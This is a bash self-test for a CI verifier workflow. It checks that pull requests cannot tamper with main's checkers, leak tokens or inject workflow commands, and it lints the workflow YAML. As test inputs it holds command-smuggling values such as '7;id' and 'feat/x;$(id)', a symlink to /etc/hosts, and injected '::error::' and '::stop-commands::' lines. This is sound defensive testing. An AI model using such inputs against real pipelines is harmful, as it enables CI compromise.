#!/usr/bin/env bash
# Self-test for verifiers.yml and its scripts (docs/plans/dx-verifier-integrity.md, Acceptance 1-7):
# verifier-detect.sh, verifier-reread.sh, run-base-verifiers.sh, verifier-lib.sh, verifier-paths.mjs,
# plus a static lint of verifiers.yml, each guard probed by breaking it in a copy.
#
#   bash .github/scripts/run-base-verifiers.test.sh
#
# A throwaway "remote" repository stands in for GitHub: main, and refs/pull/7/merge rebuilt per case.
# A copy of the scripts stands in for main's verifiers/ checkout, with five fake checkers that print
# what they saw, so a case can tell main's copy from the PR's. `gh` is a stub that prints a JSON file.
set -uo pipefail
source "$(cd "$(dirname "$0")" && pwd)/scratch-git.sh" || exit 1

here="$(cd "$(dirname "$0")" && pwd)"
workflow="$here/../workflows/verifiers.yml"
tmp="$(mktemp -d)"
trap 'rm -rf "$tmp"' EXIT
fails=0
ok() { printf '✓ %s\n' "$1"; }
bad() { printf '✗ %s\n%s\n' "$1" "${2:-}"; fails=$((fails + 1)); }
check() { if [ "$2" -eq 0 ]; then ok "$1"; else bad "$1" "${3:-}"; fi; } # <name> <0=pass> [detail]

# ── main's copy (verifiers/) ─────────────────────────────────────────────────────────────────────
V="$tmp/verifiers/.github/scripts"
mkdir -p "$V"
for f in verifier-lib.sh verifier-detect.sh verifier-reread.sh run-base-verifiers.sh verifier-paths.mjs; do
  cp "$here/$f" "$V/$f"
done
cp "$here/../verifier-paths" "$tmp/verifiers/.github/verifier-paths"

# Fake checkers: each prints MAIN and what it saw. Feature guides fails when the tree has
# needs-guide; status fails when it has fail-status; catalog prints data.txt and any token it can
# see; hold-the-bar prints its args, secret.txt's diff and a line that looks like a workflow command;
# server-actions prints its args.
cat >"$V/check-feature-guides.mjs" <<'EOF'
import { existsSync } from 'node:fs';
console.log(`MAIN feature-guides base=${process.argv[2]}`);
if (existsSync('needs-guide')) { console.log('MAIN feature-guides: a guide is missing'); process.exit(1); }
EOF
cat >"$V/check-catalog-append-only.mjs" <<'EOF'
import { execFileSync } from 'node:child_process';
import { existsSync, readFileSync } from 'node:fs';
console.log(`MAIN catalog token=${process.env.GH_TOKEN ?? 'none'}/${process.env.GITHUB_TOKEN ?? 'none'}`);
if (existsSync('data.txt')) console.log(`MAIN catalog DATA:${readFileSync('data.txt', 'utf8').trim()}`);
if (existsSync('eol.txt')) console.log(`MAIN catalog EOL:${JSON.stringify(readFileSync('eol.txt', 'utf8'))}`);
const names = execFileSync('git', ['diff', '--name-only', process.argv[2], 'HEAD'], { encoding: 'utf8' });
console.log(`MAIN catalog names=${names.trim().split('\n').join(',')}`);
EOF
cat >"$V/check-status-touched.mjs" <<'EOF'
import { existsSync } from 'node:fs';
console.log(`MAIN status skip=[${process.env.STATUS_SKIP ?? ''}] branch=[${process.env.STATUS_BRANCH ?? ''}]`);
if (existsSync('fail-status')) process.exit(1);
EOF
cat >"$V/hold-the-bar.mjs" <<'EOF'
import { execFileSync } from 'node:child_process';
console.log(`MAIN hold-the-bar args=${process.argv.slice(2).join(' ')}`);
console.log(execFileSync('git', ['diff', process.argv[2], 'HEAD', '--', 'secret.txt'], { encoding: 'utf8' }));
console.log('::error::injected by the PR');
EOF
cat >"$V/check-server-actions.mjs" <<'EOF'
console.log(`MAIN server-actions args=${process.argv.slice(2).join(' ')}`);
EOF
main_copy="$(cd "$tmp/verifiers" && find . -type f -exec cksum {} + | sort)"

# ── the remote ───────────────────────────────────────────────────────────────────────────────────
R="$tmp/remote"
r() { git -C "$R" "$@"; }
git init -q -b main "$R" && r config user.email t@t && r config user.name t
mkdir -p "$R/src" "$R/.github/scripts" "$R/docs"
echo a >"$R/src/a.ts"
echo 'process.exit(0);' >"$R/.github/scripts/x.mjs"
echo 'console.log("PR COPY"); process.exit(0);' >"$R/.github/scripts/check-feature-guides.mjs"
echo docs >"$R/docs/a.md"
r add -A && r commit -qm 'chore: base'
echo b >>"$R/src/a.ts" && r commit -qam 'chore: main moves'
main_tip="$(r rev-parse main)"

# mkpr <edit-function>: a PR branch off main, edited and committed; refs/pull/7/merge is its merge
# into main, as GitHub builds it (with plumbing, so a path the file system refuses can be merged).
# Sets head. An edit that stages through plumbing touches $tmp/noadd, so `add -A` cannot undo it.
mkpr() {
  local tree
  r checkout -q -B pr main
  rm -f "$tmp/noadd"
  (cd "$R" && "$1") || bad "mkpr: the edit $1 failed"
  [ -f "$tmp/noadd" ] || r add -A
  r commit -qm 'feat: pr' || bad "mkpr: the edit $1 changed nothing"
  head="$(r rev-parse HEAD)"
  tree="$(r merge-tree --write-tree main pr)" || bad "mkpr: the merge of $1 conflicts"
  r update-ref refs/pull/7/merge "$(r commit-tree "$tree" -p main -p pr -m 'Merge pr into main')"
  r checkout -q main
}

# The gh stub and the API's answer.
mkdir -p "$tmp/bin"
printf '#!/usr/bin/env bash\n[ -f "%s/gh-fail" ] && exit 1\ncat "%s/pr.json"\n' "$tmp" "$tmp" >"$tmp/bin/gh"
chmod +x "$tmp/bin/gh"
MERGEABLE=true # the API's .mergeable for the next api call: true, false or null
api() { # api <head> [label…]
  local sha="$1" labels='' l
  shift
  for l in "$@"; do labels="$labels${labels:+,}{\"name\":\"$l\"}"; done
  printf '{"head":{"sha":"%s"},"labels":[%s],"mergeable":%s}' "$sha" "$labels" "$MERGEABLE" >"$tmp/pr.json"
}
# PR lines that look like workflow commands, outside the window: none may appear. Ours are the
# window's own lines and the runner's final ::error.
outside_cmds() {
  local t
  t="$(sed -n 's/^::stop-commands::\([0-9a-f]\{32\}\)$/\1/p' <<<"$out" | head -n 1)"
  awk -v t="::$t::" '/^::stop-commands::[0-9a-f]+$/ && !w {w=1; next} $0==t {w=0; next} !w' <<<"$out" |
    grep -E '^::' | grep -vE '^::error title=verifiers::'
}

# run <script> [VAR=value…]: in a fresh workspace, as the workflow runs it. Sets out, code, outputs.
n=0
run() {
  local script="$1"
  shift
  n=$((n + 1))
  ws="$tmp/ws$n"
  mkdir -p "$ws/tmp"
  : >"$ws/out"
  out="$(cd "$ws" && env GITHUB_REPOSITORY=o/r PR_NUMBER=7 PR_HEAD_SHA="$head" GITHUB_OUTPUT="$ws/out" \
    RUNNER_TEMP="$ws/tmp" VERIFIER_REMOTE="$R" VERIFIER_GH="$tmp/bin/gh" VERIFIER_RETRY_SLEEP=0 \
    "$@" bash "${VDIR:-$V}/$script" 2>&1)"
  code=$?
  outputs="$(cat "$ws/out")"
}
detect() { run verifier-detect.sh "$@"; }
has() { grep -qxF "$1" <<<"$outputs"; }

# ── detect: which paths count (Acceptance 3, 6) ──────────────────────────────────────────────────
expect_changed() { # <name> <edit-function> <true|false>
  mkpr "$2"
  api "$head"
  detect
  if [ "$code" -eq 0 ] && has "changed=$3" && has skip_feature_map=false && has skip_changelog=false && has unbuildable=false; then
    ok "$1 → changed=$3"
  else
    bad "$1 → changed=$3 (exit $code)" "$outputs
$out"
  fi
}
e_src() { echo c >>src/a.ts; }
e_checker() { echo 'process.exit(0);' >.github/scripts/check-feature-guides.mjs; }
e_rename_out() { git mv .github/scripts/x.mjs src/x.mjs; }
e_delete() { git rm -q .github/scripts/x.mjs; }
e_unicode() { echo u >".github/scripts/ünï.mjs"; }
e_space() { echo s >".github/scripts/a b.mjs"; }
e_newline() { echo n >".github/scripts/a
b.mjs"; }
e_dash() { echo d >".github/scripts/-rf.mjs"; }
e_dash_root() { echo d >"./-rf.txt"; }
e_nested_attr() { echo '* -diff' >docs/.gitattributes; }
e_root_attr() { echo '* -diff' >.gitattributes; }
e_workflow() { mkdir -p .github/workflows && echo 'on: push' >.github/workflows/fake.yml; }
# A dependency bump's files. Their commands are pinned instead (check-gate-commands.mjs).
e_manifest() { echo '{}' >package.json && mkdir -p apps/web && echo '{}' >apps/web/package.json && echo 'packages: []' >pnpm-workspace.yaml; }
e_pin() { echo '{}' >.github/scripts/gate-commands.json; }
e_docs() { echo more >>docs/a.md; }
# The list names `[profileId]`: brackets are literal there, not a character class that `p` matches.
e_bracket() { mkdir -p 'apps/web/app/p/[profileId]' && echo a >'apps/web/app/p/[profileId]/mutating-actions.test.ts'; }
e_bracket_class() { mkdir -p apps/web/app/p/p && echo a >apps/web/app/p/p/mutating-actions.test.ts; }

expect_changed "a source file only" e_src false
expect_changed "a docs file only" e_docs false
expect_changed "a checker edited" e_checker true
expect_changed "a checker renamed out of a verifier path" e_rename_out true
expect_changed "a checker deleted" e_delete true
expect_changed "a non-ASCII verifier path" e_unicode true
expect_changed "a verifier path with a space" e_space true
expect_changed "a verifier path with a newline" e_newline true
expect_changed "a verifier path starting with -" e_dash true
expect_changed "a root path starting with -, not a verifier path" e_dash_root false
expect_changed "a nested .gitattributes" e_nested_attr true
expect_changed "a root .gitattributes" e_root_attr true
expect_changed "a new workflow" e_workflow true
expect_changed "the package manifests" e_manifest false
expect_changed "the pinned commands" e_pin true
expect_changed "a verifier path with brackets in its folder" e_bracket true
expect_changed "a path the brackets would match as a character class" e_bracket_class false

# changed is the LAST line written, after the skip outputs.
mkpr e_src
api "$head"
detect
check "changed is written last" "$([ "$(tail -n 1 "$ws/out")" = changed=false ] && echo 0 || echo 1)" "$outputs"

# The matched paths print inside the window.
mkpr e_checker
api "$head"
detect
tok="$(sed -n 's/^::stop-commands::\([0-9a-f]\{32\}\)$/\1/p' <<<"$out" | head -n 1)"
inside="$(awk -v t="::$tok::" '/^::stop-commands::/{w=1;next} $0==t{w=0} w' <<<"$out")"
check "detect prints the matched paths inside a random stop-commands window" \
  "$([ -n "$tok" ] && grep -qF 'check-feature-guides.mjs' <<<"$inside" && echo 0 || echo 1)" "$out"

# ── detect: skip labels and failures (Acceptance 3) ──────────────────────────────────────────────
mkpr e_src
api "$head" docs-skip-feature-map
detect
check "a skip label on a non-verifier PR forces changed=true" \
  "$([ "$code" -eq 0 ] && has changed=true && has skip_feature_map=true && has skip_changelog=false && echo 0 || echo 1)" "$outputs"
api "$head" docs-skip-changelog bug-fix
detect
check "docs-skip-changelog forces changed=true" \
  "$([ "$code" -eq 0 ] && has changed=true && has skip_changelog=true && has skip_feature_map=false && echo 0 || echo 1)" "$outputs"
api "$head" 'docs-skip-changelog ' DOCS-SKIP-CHANGELOG
detect
check "a near-miss label is not a skip" "$([ "$code" -eq 0 ] && has changed=false && echo 0 || echo 1)" "$outputs"

# A merge ref built on another head (the head moved, or GitHub has not rebuilt it): fail, no answer.
stale_head="$head"
mkpr e_docs
head_new="$head"
head="$stale_head"
api "$stale_head"
detect
check "a merge ref not built on the head, the API agreeing it is current and mergeable, fails detect" \
  "$([ "$code" -ne 0 ] && ! grep -q '^changed=' <<<"$outputs" && echo 0 || echo 1)" "$code $outputs
$out"
MERGEABLE=null
api "$stale_head"
detect
check "the same with mergeable still null (GitHub computing) fails detect: it waits" \
  "$([ "$code" -ne 0 ] && ! grep -q '^changed=' <<<"$outputs" && echo 0 || echo 1)" "$code $outputs"
MERGEABLE=false
api "$stale_head"
detect
check "a conflicting PR (no merge ref, mergeable false) is unbuildable: no wait, and the re-read fails it" \
  "$([ "$code" -eq 0 ] && has unbuildable=true && has changed=true && has skip_feature_map=false && [ "$(tail -n 1 "$ws/out")" = changed=true ] && echo 0 || echo 1)" "$code $outputs"
MERGEABLE=true
api "$head_new" docs-skip-changelog
detect
check "a stale run (the API's head moved) is unbuildable, and passes no skip on" \
  "$([ "$code" -eq 0 ] && has unbuildable=true && has changed=true && has skip_changelog=false && echo 0 || echo 1)" "$code $outputs"
head="$head_new"

# The API cannot be read: fail, no answer.
api "$head"
touch "$tmp/gh-fail"
detect
rm -f "$tmp/gh-fail"
check "an unreadable PR fails detect with no answer" \
  "$([ "$code" -ne 0 ] && ! grep -q '^changed=' <<<"$outputs" && echo 0 || echo 1)" "$outputs"

# An API answer that is not the expected shape.
printf '{"head":{"sha":"nope"},"labels":[]}' >"$tmp/pr.json"
detect
check "a malformed API answer fails detect" "$([ "$code" -ne 0 ] && ! grep -q '^changed=' <<<"$outputs" && echo 0 || echo 1)" "$outputs"

# Inputs that are not what the workflow sends.
api "$head"
detect PR_NUMBER='7;id'
check "a non-numeric PR number is refused" "$([ "$code" -ne 0 ] && grep -qF 'PR_NUMBER is not a number' <<<"$out" && echo 0 || echo 1)" "$out"
detect PR_HEAD_SHA=HEAD
check "a head that is not 40 hex is refused" "$([ "$code" -ne 0 ] && grep -qF 'PR_HEAD_SHA is not 40 hex' <<<"$out" && echo 0 || echo 1)" "$out"

# main's copy has no path list.
VDIR="$tmp/nolist/.github/scripts"
mkdir -p "$VDIR" && cp "$V"/* "$VDIR/"
detect
check "a missing verifier-paths list fails detect" "$([ "$code" -ne 0 ] && ! grep -q '^changed=' <<<"$outputs" && echo 0 || echo 1)" "$outputs"
unset VDIR

# ── reread (Acceptance 3, the re-read after approval) ────────────────────────────────────────────
reread() { run verifier-reread.sh "$@"; }
mkpr e_src
api "$head" docs-skip-feature-map docs-skip-changelog
reread DETECT_SKIP_FEATURE_MAP=true DETECT_SKIP_CHANGELOG=true
check "reread keeps a skip detect passed on while its label remains" \
  "$([ "$code" -eq 0 ] && has skip_feature_map=true && has skip_changelog=true && echo 0 || echo 1)" "$outputs"
api "$head" docs-skip-changelog
reread DETECT_SKIP_FEATURE_MAP=true DETECT_SKIP_CHANGELOG=true
check "reread drops a skip whose label was removed while the run waited" \
  "$([ "$code" -eq 0 ] && has skip_feature_map=false && has skip_changelog=true && echo 0 || echo 1)" "$outputs"
api "$head" docs-skip-feature-map docs-skip-changelog
reread DETECT_SKIP_FEATURE_MAP=false DETECT_SKIP_CHANGELOG=TRUE
check "reread grants no skip detect did not pass on as the literal true" \
  "$([ "$code" -eq 0 ] && has skip_feature_map=false && has skip_changelog=false && echo 0 || echo 1)" "$outputs"
api "$head"
reread DETECT_UNBUILDABLE=true
check "reread fails an unbuildable run even when the head is back where it was" \
  "$([ "$code" -ne 0 ] && [ -z "$outputs" ] && echo 0 || echo 1)" "$outputs"
api "$(r rev-parse main)" docs-skip-feature-map
reread DETECT_SKIP_FEATURE_MAP=true
check "reread fails when the head moved" "$([ "$code" -ne 0 ] && [ -z "$outputs" ] && echo 0 || echo 1)" "$outputs"

# ── the runner (Acceptance 1, 7) ─────────────────────────────────────────────────────────────────
runner() { run run-base-verifiers.sh "$@"; }

# Acceptance 1: the PR edits its own copy of the checker to pass and trips it; main's copy fails it.
e_accept1() {
  echo 'console.log("PR COPY"); process.exit(0);' >.github/scripts/check-feature-guides.mjs
  echo x >needs-guide
}
mkpr e_accept1
runner
check "a PR that edits a checker to pass is failed by main's copy" \
  "$([ "$code" -ne 0 ] && grep -qF 'MAIN feature-guides: a guide is missing' <<<"$out" && ! grep -qF 'PR COPY' <<<"$out" && echo 0 || echo 1)" "$out"
check "every checker runs after one fails" \
  "$([ "$(grep -cE '^MAIN (feature-guides base|catalog token|status skip|hold-the-bar args|server-actions args)' <<<"$out")" -eq 5 ] && echo 0 || echo 1)" "$out"

# A clean PR passes, with the merge ref's first parent as the base, and hold-the-bar's --committed.
mkpr e_src
runner STATUS_BRANCH='feat/x;$(id)'
merge1="$(r rev-parse refs/pull/7/merge^1)"
check "a clean PR passes" "$([ "$code" -eq 0 ] && echo 0 || echo 1)" "$out"
check "the base is the merge ref's first parent" \
  "$([ "$merge1" = "$main_tip" ] && grep -qF "MAIN feature-guides base=$main_tip" <<<"$out" && echo 0 || echo 1)" "$out"
check "hold-the-bar runs with --committed" "$(grep -qF "MAIN hold-the-bar args=$main_tip --committed" <<<"$out" && echo 0 || echo 1)" "$out"
check "the branch name reaches the status guard as data" \
  "$(grep -qF 'MAIN status skip=[] branch=[feat/x;$(id)]' <<<"$out" && echo 0 || echo 1)" "$out"

# No token reaches a checker.
runner GH_TOKEN=secret-token GITHUB_TOKEN=secret-token
check "no token reaches a checker" "$(grep -qF 'MAIN catalog token=none/none' <<<"$out" && echo 0 || echo 1)" "$out"

# The checkers' output is inside the window, and the PR's line cannot issue a command.
runner
tok="$(sed -n 's/^::stop-commands::\([0-9a-f]\{32\}\)$/\1/p' <<<"$out" | head -n 1)"
inside="$(awk -v t="::$tok::" '/^::stop-commands::/{w=1;next} $0==t{w=0} w' <<<"$out")"
outside="$(awk -v t="::$tok::" '/^::stop-commands::/{w=1;next} $0==t{w=0;next} !w' <<<"$out")"
check "checker output prints inside a random stop-commands window" \
  "$([ -n "$tok" ] && grep -qF '::error::injected by the PR' <<<"$inside" && ! grep -qF 'injected' <<<"$outside" && echo 0 || echo 1)" "$out"

# Skips: only the literal true, and the feature-guides one skips only that checker.
runner SKIP_FEATURE_MAP=true SKIP_CHANGELOG=true
check "SKIP_FEATURE_MAP=true skips feature guides only" \
  "$([ "$code" -eq 0 ] && ! grep -qF 'MAIN feature-guides' <<<"$out" && grep -qF 'MAIN catalog' <<<"$out" && echo 0 || echo 1)" "$out"
check "SKIP_CHANGELOG=true reaches the status guard as STATUS_SKIP" \
  "$(grep -qF 'MAIN status skip=[docs-skip-changelog label]' <<<"$out" && echo 0 || echo 1)" "$out"
runner SKIP_FEATURE_MAP=TRUE SKIP_CHANGELOG=1
check "a skip that is not the literal true skips nothing" \
  "$(grep -qF 'MAIN feature-guides' <<<"$out" && grep -qF 'MAIN status skip=[]' <<<"$out" && echo 0 || echo 1)" "$out"

# A checker missing from main's copy fails, and the others still run.
VDIR="$tmp/missing/.github/scripts"
mkdir -p "$VDIR" && cp "$V"/* "$VDIR/" && cp "$tmp/verifiers/.github/verifier-paths" "$tmp/missing/.github/"
rm "$VDIR/check-catalog-append-only.mjs"
runner
check "a checker missing from main's copy fails the run" \
  "$([ "$code" -ne 0 ] && grep -qF "check-catalog-append-only.mjs is missing from main's copy" <<<"$out" && grep -qF 'MAIN hold-the-bar' <<<"$out" && echo 0 || echo 1)" "$out"
unset VDIR

# Acceptance 7: a PR symlink is read as its link text; a PR .gitattributes hides nothing.
e_hostile() {
  echo u >src/ünï.ts
  ln -s /etc/hosts data.txt
  printf 'secret.txt -diff\neol.txt text eol=crlf\n' >.gitattributes
  printf 'HIDDEN-LINE\n' >secret.txt
  printf 'line\n' >eol.txt
}
mkpr e_hostile
runner
check "a PR symlink is read as its link text, not followed" \
  "$(grep -qF 'MAIN catalog DATA:/etc/hosts' <<<"$out" && echo 0 || echo 1)" "$out"
check "a checker sees a non-ASCII path unquoted" "$(grep -qF 'src/ünï.ts' <<<"$out" && echo 0 || echo 1)" "$out"
check "a PR .gitattributes -diff does not hide a line from the diff" \
  "$(grep -qF '+HIDDEN-LINE' <<<"$out" && echo 0 || echo 1)" "$out"
check "a PR .gitattributes eol=crlf does not change what a checker reads" \
  "$(grep -qF 'MAIN catalog EOL:"line\n"' <<<"$out" && echo 0 || echo 1)" "$out"
check "the runner prints no PR line as a command outside the window" "$([ -z "$(outside_cmds)" ] && echo 0 || echo 1)" "$(outside_cmds)"

# A path git cannot write (a component over 255 bytes) under a newline and a command-like line: git's
# own error names it while pr/ is built, in detect (no approval) and in the runner.
long="$(printf 'L%.0s' $(seq 1 300))"
e_badpath() {
  local blob
  blob="$(echo z | git hash-object -w --stdin)"
  git update-index --add --cacheinfo "100644,$blob,q
::warning::from-a-path
::stop-commands::pr-token
x/$long"
  touch "$tmp/noadd"
}
mkpr e_badpath
api "$head"
detect
check "detect prints no PR path as a command outside the window" "$([ -z "$(outside_cmds)" ] && echo 0 || echo 1)" "$(outside_cmds)
$out"
check "git did print that path (inside the window), so the case tests something" \
  "$(grep -qxF '::warning::from-a-path' <<<"$out" && echo 0 || echo 1)" "$out"
runner
check "the runner prints no PR path as a command outside the window" "$([ -z "$(outside_cmds)" ] && echo 0 || echo 1)" "$(outside_cmds)"

# Probes: break each of those two guards in a copy of the lib and watch its case go red.
probe_lib() { # <name> <sed expression> <grep that must now FAIL to match>
  VDIR="$tmp/probe$n/.github/scripts"
  mkdir -p "$VDIR" && cp "$V"/* "$VDIR/" && cp "$tmp/verifiers/.github/verifier-paths" "$tmp/probe$n/.github/"
  sed "$2" "$V/verifier-lib.sh" >"$VDIR/verifier-lib.sh"
  if cmp -s "$V/verifier-lib.sh" "$VDIR/verifier-lib.sh"; then
    bad "probe: $1 (the edit did not apply)"
    unset VDIR
    return
  fi
  runner
  # The run must still complete and the property be visibly lost: a probe that is red only because
  # the edit broke the script would prove nothing.
  if [ "$code" -eq 0 ] && ! grep -qF "$3" <<<"$out"; then ok "probe: $1 loses its case"; else bad "probe: $1 (exit $code; case still holds)" "$out"; fi
  unset VDIR
}
mkpr e_hostile
probe_lib "core.symlinks not false" 's/GIT_CONFIG_VALUE_0=false/GIT_CONFIG_VALUE_0=true/' 'MAIN catalog DATA:/etc/hosts'
probe_lib "attr.tree not set (-diff)" '/attr\.tree/d' '+HIDDEN-LINE'
probe_lib "attr.tree not set (eol)" '/attr\.tree/d' 'MAIN catalog EOL:"line\n"'
probe_lib "attr.tree set after the checkout (eol)" '/attr\.tree/d; s/^  VERIFIER_BASE="\$base"$/  git -C "$dir" config attr.tree "$base"; VERIFIER_BASE="$base"/' 'MAIN catalog EOL:"line\n"'

# ── label literals agree with the checkers ───────────────────────────────────────────────────────
lit() { grep -o "SKIP_LABEL = '[^']*'" "$here/$1" | cut -d"'" -f2; }
fm_lib="$(sed -n "s/^VERIFIER_SKIP_FEATURE_MAP_LABEL='\([^']*\)'$/\1/p" "$here/verifier-lib.sh")"
cl_lib="$(sed -n "s/^VERIFIER_SKIP_CHANGELOG_LABEL='\([^']*\)'$/\1/p" "$here/verifier-lib.sh")"
check "the feature-map label matches check-feature-guides.mjs" \
  "$([ -n "$fm_lib" ] && [ "$fm_lib" = "$(lit check-feature-guides.mjs)" ] && echo 0 || echo 1)" "lib=$fm_lib"
check "the changelog label matches check-status-touched.mjs" \
  "$([ -n "$cl_lib" ] && [ "$cl_lib" = "$(lit check-status-touched.mjs)" ] && echo 0 || echo 1)" "lib=$cl_lib"

# Main's copy was only read.
check "the verifiers/ copy is unchanged by every run" \
  "$([ "$(cd "$tmp/verifiers" && find . -type f -exec cksum {} + | sort)" = "$main_copy" ] && echo 0 || echo 1)"

# ── static lint of verifiers.yml (Acceptance 5, and the plan's never-list) ─────────────────────────
# An ALLOWLIST, not a denylist: every line is a plain `key:` line, every key is one this workflow
# uses, and every line carrying `${{` is one of the exact lines below. A quoted key, a flow mapping, a
# block scalar, `shell:`, `working-directory:`, `container:`, a `NODE_OPTIONS`/`BASH_ENV` env entry or
# an expression anywhere new is therefore a breach without being named. The checks after it pin the
# structure. lint <file> prints one line per breach.
LINT_KEYS=' name on pull_request_target branches types permissions contents pull-requests concurrency
  group cancel-in-progress jobs detect verifiers runs-on outputs changed skip_feature_map skip_changelog
  unbuildable steps uses with path persist-credentials id env run needs if environment GH_TOKEN
  PR_NUMBER PR_HEAD_SHA STATUS_BRANCH SKIP_FEATURE_MAP SKIP_CHANGELOG DETECT_SKIP_FEATURE_MAP
  DETECT_SKIP_CHANGELOG DETECT_UNBUILDABLE timeout-minutes '
LINT_EXPR_LINES="$(cat <<'LINES'
  group: verifiers-${{ github.event.pull_request.number }}
      changed: ${{ steps.detect.outputs.changed }}
      skip_feature_map: ${{ steps.detect.outputs.skip_feature_map }}
      skip_changelog: ${{ steps.detect.outputs.skip_changelog }}
      unbuildable: ${{ steps.detect.outputs.unbuildable }}
          GH_TOKEN: ${{ github.token }}
          PR_NUMBER: ${{ github.event.pull_request.number }}
          PR_HEAD_SHA: ${{ github.event.pull_request.head.sha }}
    if: ${{ always() }}
    environment: ${{ (needs.detect.result == 'success' && (needs.detect.outputs.changed == 'false' || needs.detect.outputs.unbuildable == 'true')) && 'verifier-none' || 'verifier-change' }}
          DETECT_SKIP_FEATURE_MAP: ${{ needs.detect.outputs.changed == 'true' && needs.detect.outputs.skip_feature_map || 'false' }}
          DETECT_SKIP_CHANGELOG: ${{ needs.detect.outputs.changed == 'true' && needs.detect.outputs.skip_changelog || 'false' }}
          DETECT_UNBUILDABLE: ${{ needs.detect.outputs.unbuildable }}
          STATUS_BRANCH: ${{ github.head_ref }}
          SKIP_FEATURE_MAP: ${{ steps.reread.outputs.skip_feature_map }}
          SKIP_CHANGELOG: ${{ steps.reread.outputs.skip_changelog }}
LINES
)"
lint() {
  local f="$1" s line key keys
  # shellcheck disable=SC2086 # word splitting is the point: one space-separated list
  keys=" $(echo $LINT_KEYS) "
  # Comments out (whole-line and trailing ` # …`), and blank lines, so the header's prose is not linted.
  s="$(sed -e '/^[[:space:]]*#/d' -e 's/[[:space:]]#.*$//' -e '/^[[:space:]]*$/d' "$f")"
  while IFS= read -r line; do
    if [[ ! "$line" =~ ^\ *(-\ )?([A-Za-z_-]+):(\ .*)?$ ]]; then
      echo "not a plain key line: $line"
      continue
    fi
    key="${BASH_REMATCH[2]}"
    case "$keys" in *" $key "*) ;; *) echo "key not allowed: $line" ;; esac
    case "$line" in *'${{'*) grep -qxF -- "$line" <<<"$LINT_EXPR_LINES" || echo "expression not allowed: $line" ;; esac
    case "$line" in *'{'*) case "$line" in *'${{'* | 'permissions: {}') ;; *) echo "flow mapping: $line" ;; esac ;; esac
    # A flow sequence can hide a step (`steps: [run: …]`): only the two exact `[` lines.
    case "$line" in *'['*)
      case "$line" in '    branches: [main]' | '    types: [opened, synchronize, reopened, edited, labeled, unlabeled]') ;;
        *) echo "flow sequence: $line" ;; esac ;;
    esac
    # No anchor, alias, tag, block scalar or quoted scalar as a value.
    [[ "$line" =~ ^\ *(-\ )?[A-Za-z_-]+:\ +[\&\*\!\|\>\'\"] ]] && echo "value form not allowed: $line"
    case "$line" in *runs-on:*) [ "$line" = '    runs-on: ubuntu-latest' ] || echo "runner not allowed: $line" ;; esac
    case "$line" in *' run:'*) [[ "$line" =~ ^\ +run:\ bash\ verifiers/\.github/scripts/[a-z-]+\.sh$ ]] || echo "run line: $line" ;; esac
    case "$line" in *' uses:'*) [[ "$line" =~ ^\ +-\ uses:\ actions/checkout@[0-9a-f]{40}$ ]] || echo "uses: $line" ;; esac
    case "$line" in *': write'* | *write-all* | *read-all*) echo "write or broad permission: $line" ;; esac
  done <<<"$s"
  # Every expression line, and these plain lines, must be present.
  while IFS= read -r line; do
    grep -qxF -- "$line" <<<"$s" || echo "missing: $line"
  done <<<"$LINT_EXPR_LINES
  pull_request_target:
    branches: [main]
permissions: {}
  cancel-in-progress: false
    needs: detect"
  # Exactly two jobs, detect and verifiers.
  [ "$(sed -n '/^jobs:/,$p' <<<"$s" | grep -E '^  [^ ]')" = "$(printf '  detect:\n  verifiers:')" ] ||
    echo "jobs other than detect and verifiers"
  # One trigger, one if:, both jobs read-only on exactly contents and pull-requests.
  [ "$(grep -cE '^  [a-z_]+:' <<<"$(sed -n '/^on:/,/^[a-z]/p' <<<"$s")")" -eq 1 ] || echo "on: has more than one event"
  [ "$(grep -cE '^[[:space:]]+if:' <<<"$s")" -eq 1 ] || echo "if: appears more than once"
  [ "$(grep -cxF '      contents: read' <<<"$s")" -eq 2 ] || echo "contents: read is not on both jobs"
  [ "$(grep -cxF '      pull-requests: read' <<<"$s")" -eq 2 ] || echo "pull-requests: read is not on both jobs"
  [ "$(grep -cE '^      [a-z-]+: [a-z]+$' <<<"$(sed -n '/^    permissions:/,/^    [a-z]/p' <<<"$s")")" -eq 4 ] ||
    echo "a job grants a permission beyond contents and pull-requests"
  # Each job has the one time limit, at job level (a step's would leave the checkout unbounded).
  for key in detect verifiers; do
    [ "$(awk -v job="  $key:" '/^  [^ ]/ { on = ($0 == job) } on' <<<"$s" | grep -cxF '    timeout-minutes: 10')" -eq 1 ] ||
      echo "$key does not set timeout-minutes: 10"
  done
  [ "$(grep -c 'timeout-minutes' <<<"$s")" -eq 2 ] || echo "timeout-minutes is set somewhere else"
  # Every checkout keeps no credentials and checks out main's own copy into verifiers/.
  [ "$(grep -cE 'uses: ' <<<"$s")" -eq "$(grep -cxF '          persist-credentials: false' <<<"$s")" ] ||
    echo "a checkout keeps its credentials"
  [ "$(grep -cE 'uses: ' <<<"$s")" -eq "$(grep -cxF '          path: verifiers' <<<"$s")" ] || echo "a checkout is not into verifiers/"
  # In verifiers, the re-read is the first run: (only the checkout before it), the runner the last.
  local runs
  runs="$(sed -n '/^  verifiers:/,$p' <<<"$s" | grep -E '^[[:space:]]+run:' | sed 's/.*scripts\///')"
  [ "$(head -n 1 <<<"$runs")" = verifier-reread.sh ] || echo "the re-read is not verifiers' first run step"
  [ "$(tail -n 1 <<<"$runs")" = run-base-verifiers.sh ] || echo "the runner is not verifiers' last step"
  [ "$(sed -n '/^  verifiers:/,$p' <<<"$s" | grep -cE '^[[:space:]]+- ')" -eq 3 ] || echo "verifiers has other steps"
  [ "$(sed -n '/^  detect:/,/^  verifiers:/p' <<<"$s" | grep -E '^[[:space:]]+run:' | sed 's/.*scripts\///')" = verifier-detect.sh ] ||
    echo "detect does not run verifier-detect.sh alone"
}

breaches="$(lint "$workflow")"
check "verifiers.yml passes its lint" "$([ -z "$breaches" ] && echo 0 || echo 1)" "$breaches"

# Each lint rule, probed: break the workflow in a copy and expect at least one breach.
probe_yml() { # <name> <sed expression>  (or "append" <text>)
  local copy="$tmp/lint$n.yml"
  n=$((n + 1))
  if [ "$2" = append ]; then
    { cat "$workflow"; printf '%s\n' "$3"; } >"$copy"
  else
    sed "$2" "$workflow" >"$copy"
  fi
  if cmp -s "$workflow" "$copy"; then
    bad "lint probe: $1 (the edit did not apply)"
  elif [ -n "$(lint "$copy")" ]; then
    ok "lint probe: $1 is caught"
  else
    bad "lint probe: $1 passes the lint"
  fi
}
probe_yml "cancel-in-progress: true" 's/cancel-in-progress: false/cancel-in-progress: true/'
probe_yml "!cancelled() for always()" 's/always()/!cancelled()/'
probe_yml "an environment chosen without detect's result" "s/needs.detect.result == 'success' && //"
probe_yml "no branches filter" '/branches: \[main\]/d'
